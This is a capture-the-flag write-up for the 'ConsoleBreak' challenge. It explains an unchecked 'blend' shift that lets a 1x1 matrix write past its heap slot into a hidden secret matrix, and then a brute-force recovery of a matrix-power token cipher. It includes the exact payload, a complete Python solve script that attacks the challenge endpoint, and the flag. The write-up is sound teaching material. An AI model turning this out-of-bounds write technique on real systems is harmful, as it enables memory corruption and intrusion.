# Homework — ConsoleBreak (500 pts)

**Flag:** `NHNC{y0u_c4nt_di4g0n4l1z3_y0ur_w4y_0ut_0f_h0m3w0rk_da07e11d33b54e46b3076f736e5020ab}`

## Challenge

> Bro's trying to use his homework to make a challenge.

**Remote:** `http://chal3.teagod.tech:8000/` — a CTFd instancer page that spawns a per-player
`nc <host> <port>` TCP endpoint running the `chall` binary.

**Handout:** `handout/chal.zip` containing:
- `chall` — a ~2 MB static amd64 PIE ELF (the service binary).
- `Dockerfile`, `docker-compose.yml` — the deployment wrapper.
- `flag.txt` — placeholder, real flag is injected per-instance.

## Recon

`chall` is an interactive "matrix homework" REPL. It reads the dimensions and contents of two
user-supplied matrices `X` and `Y`, then an operation name (`+`, `-`, `*`, or `blend <shift>`),
and prints the result. Values are stored as Boost `cpp_dec_float`-style high-precision decimals
(`sizeof(Real) == 128` bytes, confirmed from the binary's own debug output).

Alongside `X` and `Y`, the process keeps a **hidden 2×2 secret matrix `A = [[a, b], [c, d]]`**
allocated on the same heap, back-to-back with the user's matrices — this is the "homework"
matrix the theme refers to (trace/determinant → eigenvalues → diagonalizability, hence
`y0u_c4nt_di4g0n4l1z3_y0ur_w4y_0ut_0f_h0m3w0rk`). Disassembly of the matrix-op routines
(`func_matrix_ops_2a0e0_2ad00.txt`, `func_27d10_vector_ctor.txt` in the attempt notes) and the
service's own `[debug]` prints (heap allocation addresses for `X row 0`, `Y row 0`, `A[0][0]`,
`A[0][1]`, `A[1][0]`, `A[1][1]`, all 128-byte-aligned slots) confirmed the object layout without
needing a decompiler.

## Vulnerability / key insight

**General lesson: an unchecked "shift"/index parameter on a heap object lets you write past the
end of one allocation and land inside the *next* allocation — turning a plain OOB write into
targeted corruption of whatever the allocator happened to place next to it.**

The `blend <shift>` operation is meant to linearly combine `X` and `Y` element-wise using
`shift` as an offset into `Y`'s row buffer. For a general `N×M` matrix this stays in bounds, but
for the degenerate **`1×1`** case the code doesn't clamp `shift` to the single valid slot — it
happily walks `shift` slots (`shift * sizeof(Real)` bytes) past `Y[0]`. The service's own debug
trace spells out the geometry:

```
from Y row 0 to A[0][1]:
        byte_delta     = 384
        slot_delta     = 3     (384 / 128)
        use shift      = 3
```

So `blend 3` on a `1×1` matrix writes straight into the hidden matrix's `A[0][1]` slot (i.e. `b`
in `A = [[a,b],[c,d]]`), using the value the attacker supplied as `Y[0][0]`. Sending:

```
1 1
1 1
0
3e89
blend 3
```

(`X = [[0]]`, `Y = [[3e89]]`, then `blend 3`) sets `b = 3e89` in the secret matrix, and also
happens to satisfy the service's internal "is this matrix a valid homework problem"
(non-diagonalizable / complex-eigenvalue) sanity check, so execution proceeds.

Once `b` is attacker-**chosen**, the second half of the challenge collapses. After the corrupting
`blend`, the service prints an oracle:

```
n = 949532
a_plus_d = <trace of A>
bc       = <b*c product>
C = [(x0,y0), (x1,y1), ...]   # A^n applied to a hidden token's byte-pairs
```

This is a linear-recurrence / matrix-power encryption of a 32-byte one-time token `T`: each pair
`(x_i, y_i)` is `A^n · v_i` for some hidden per-byte vector `v_i` (first coordinate = the token
byte). To invert it you need the full matrix `A`. The oracle leaks:
- `b` — known exactly (we chose it: `3e89`).
- `trace = a + d` — printed directly.
- `bc = b*c` → since `b` is known, `c = bc / b` is recovered exactly.
- The only unknown left is the eigenvalue **split** `r` where `a = s + r`, `d = s − r`,
  `s = trace/2` — a single scalar that the challenge picks randomly from a bounded range
  (empirically `~1e18 .. 4e18`, signed).

That is a **1-D brute-force search**, not a cryptographic break: for each candidate `r`, build
`A_r`, compute `A_r^n` (fast exponentiation over `Decimal`), invert it, apply the inverse to every
`(x_i, y_i)` pair, and check whether the decoded first coordinates are all printable ASCII (the
token) and the second coordinates land in the constructor's expected magnitude band. The correct
`r` is the only one producing a fully printable 32-byte token with numerically clean (near-integer)
decoded coordinates — everything else decodes to garbage. Send that recovered token `T` back and
the service prints the real flag.

## Exploitation

1. **Trigger the OOB write / corrupt the secret matrix.** Connect, send a `1×1` matrix pair with
   `Y[0][0] = 3e89` and `blend 3`. This overwrites the hidden matrix's `b` entry with a known
   value and passes the service's internal check.
2. **Capture the oracle.** Read until the `T:` prompt; parse `n`, `a_plus_d` (trace), `bc`, and the
   list of `C` ciphertext pairs.
3. **Recover the secret matrix.** `c = bc / b` (b is known — we chose it). Search the bounded
   split range `r ∈ [±1e18, ±4e18]` for the value that makes `A_r^{-n} · C_i` decode to 32
   printable ASCII bytes with the expected second-coordinate magnitude.
4. **Answer the token.** Send the decoded token back over the same connection; the service
   replies with the flag.

`writeup/submission/solve/solve.py` (curated from the winning `solve/attempt-codex-01/solve_endpoint.py`)
implements all four steps and works against both a locally-run binary (`--local`) and the live
remote instance (`--host/--port`, or an `endpoint.txt` dropped next to it):

```python
# solve/attempt-codex-01/solve_endpoint.py — the script that captured the flag (curated copy in writeup/submission/solve/solve.py)
from __future__ import annotations

import argparse
import re
import socket
import subprocess
import sys
from decimal import Decimal, ROUND_HALF_UP, getcontext
from pathlib import Path

getcontext().prec = 900
getcontext().Emax = 999999999
getcontext().Emin = -999999999

DEFAULT_B = "3e89"
SPLIT_LOW = Decimal(10**18)
SPLIT_HIGH = Decimal(4 * 10**18)
Y_LOW = Decimal(10**12)
Y_HIGH = Decimal(9 * 10**12)


def initial_payload(b_text: str) -> bytes:
    # 1x1 matrices, X=[[0]], Y=[[b_text]], then the OOB "blend 3" that
    # overwrites the hidden matrix's A[0][1] (=b) with our chosen value.
    return f"1 1\n1 1\n0\n{b_text}\nblend 3\n".encode()


def matmul(A, Bm):
    return [
        [A[0][0]*Bm[0][0] + A[0][1]*Bm[1][0], A[0][0]*Bm[0][1] + A[0][1]*Bm[1][1]],
        [A[1][0]*Bm[0][0] + A[1][1]*Bm[1][0], A[1][0]*Bm[0][1] + A[1][1]*Bm[1][1]],
    ]


def matpow(A, n: int):
    R = [[Decimal(1), Decimal(0)], [Decimal(0), Decimal(1)]]
    while n:
        if n & 1:
            R = matmul(R, A)
        A = matmul(A, A)
        n >>= 1
    return R


def inv2(M):
    det = M[0][0]*M[1][1] - M[0][1]*M[1][0]
    return [[M[1][1]/det, -M[0][1]/det], [-M[1][0]/det, M[0][0]/det]]


def mv(M, v):
    return [M[0][0]*v[0] + M[0][1]*v[1], M[1][0]*v[0] + M[1][1]*v[1]]


def parse_oracle(text: str):
    n = int(re.search(r"n =\s*(\d+)", text).group(1))
    trace = Decimal(re.search(r"a_plus_d =\s*([^\n]+)", text).group(1).strip())
    bc = Decimal(re.search(r"bc =\s*([^\n]+)", text).group(1).strip())
    c_blob = re.search(r"C =\s*(\[.*\])\s*T:", text, re.S).group(1)
    pairs = [(Decimal(a), Decimal(b)) for a, b in re.findall(r"\(([^,()]+),([^,()]+)\)", c_blob)]
    return n, trace, bc, pairs


def score_vectors(vectors):
    printable, y_in_range, err, chars = 0, 0, Decimal(0), []
    for x, y in vectors:
        xi = int(x.to_integral_value(rounding=ROUND_HALF_UP))
        yi = y.to_integral_value(rounding=ROUND_HALF_UP)
        err += abs(x - Decimal(xi)) + abs(y - yi) / Decimal(10**10)
        if 0x21 <= xi <= 0x7e:
            printable += 1
            chars.append(chr(xi))
        else:
            chars.append("?")
        if Y_LOW <= yi <= Y_HIGH:
            y_in_range += 1
    return printable, y_in_range, err, "".join(chars)


def decode_by_split_search(n, trace, bc, pairs, b_value):
    """b is known (we chose it). c = bc/b. Only the eigenvalue split r is
    unknown; brute-force it over its bounded random range and keep the
    candidate that decodes to a fully-printable 32-byte token."""
    c = bc / b_value
    s = trace / Decimal(2)
    rows = []
    for sign in (Decimal(1), Decimal(-1)):
        for idx in range(41):
            r = sign * (SPLIT_LOW + (SPLIT_HIGH - SPLIT_LOW) * Decimal(idx) / Decimal(40))
            A = [[s + r, b_value], [c, s - r]]
            try:
                Minv = inv2(matpow(A, n))
                vectors = [mv(Minv, p) for p in pairs]
                printable, y_in_range, err, token = score_vectors(vectors)
            except Exception:
                continue
            if printable == 32 and y_in_range == 32:
                rows.append((err, token))
    if not rows:
        return None
    rows.sort(key=lambda row: row[0])
    return rows[0][1]


def read_until_sock(sock, marker: bytes, limit=8_000_000) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(65536)
        if not chunk:
            break
        data.extend(chunk)
        if len(data) > limit:
            raise RuntimeError("remote output too large before marker")
    return bytes(data)


def solve_remote_once(host, port, timeout, b_text):
    b_value = Decimal(b_text)
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(initial_payload(b_text))
        oracle = read_until_sock(sock, b"T:")
        n, trace, bc, pairs = parse_oracle(oracle.decode("latin-1", errors="replace"))
        token = decode_by_split_search(n, trace, bc, pairs, b_value)
        sock.sendall(token.encode("latin-1") + b"\n")
        tail = read_until_sock(sock, b"}", limit=1_000_000)
    return (oracle + token.encode("latin-1") + b"\n" + tail).decode("latin-1", errors="replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument("--b", default=DEFAULT_B)
    args = ap.parse_args()
    transcript = solve_remote_once(args.host, args.port, args.timeout, args.b)
    sys.stdout.write(transcript)
    flags = re.findall(r"NHNC\{[^}\n]*\}", transcript)
    if flags:
        print(f"\nFLAG={flags[-1]}")
    return 0 if flags else 1


if __name__ == "__main__":
    raise SystemExit(main())
```

(The full curated, runnable version — with retry loop, local-binary mode, and file-based endpoint
lookup — lives at `writeup/submission/solve/solve.py`.)

## Flag + lesson

`NHNC{y0u_c4nt_di4g0n4l1z3_y0ur_w4y_0ut_0f_h0m3w0rk_da07e11d33b54e46b3076f736e5020ab}`

It worked because the challenge's cryptographic-looking oracle (a matrix-power token cipher) was
only as strong as the secrecy of its key matrix — and the key matrix's memory address was
adjacent to a heap object the attacker fully controlled through an unchecked degenerate-case
(`1×1`) index/shift. **Lesson:** any "index/shift/offset" parameter that is validated for the
general case but not the edge case (here, a single-element matrix) is a classic OOB-write vector;
and once *any* entry of a linear-algebra secret is leaked or corrupted to a known value, check
whether the remaining unknowns collapse to a small, brute-forceable search space rather than
assuming the whole crypto primitive is still intact.
